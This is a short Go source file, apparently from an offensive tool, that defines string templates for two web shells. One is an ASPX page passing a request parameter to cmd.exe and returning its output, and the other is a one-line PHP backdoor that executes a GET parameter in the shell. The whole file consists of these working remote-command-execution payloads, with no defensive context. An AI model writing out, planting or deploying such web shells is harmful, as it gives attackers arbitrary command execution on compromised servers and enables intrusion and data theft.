package templates

const aspxTemplate = `<%@ Page Language="C#" %><%` +
	` System.Diagnostics.Process p = new System.Diagnostics.Process();` +
	` p.StartInfo.FileName = "cmd.exe";` +
	` p.StartInfo.Arguments = "/c " + Request["PARAM"];` +
	` p.StartInfo.RedirectStandardOutput = true;` +
	` p.StartInfo.UseShellExecute = false;` +
	` p.Start();` +
	` Response.Write(p.StandardOutput.ReadToEnd()); %>`

const phpTemplate = "<?=`$_GET[%s]`?>"
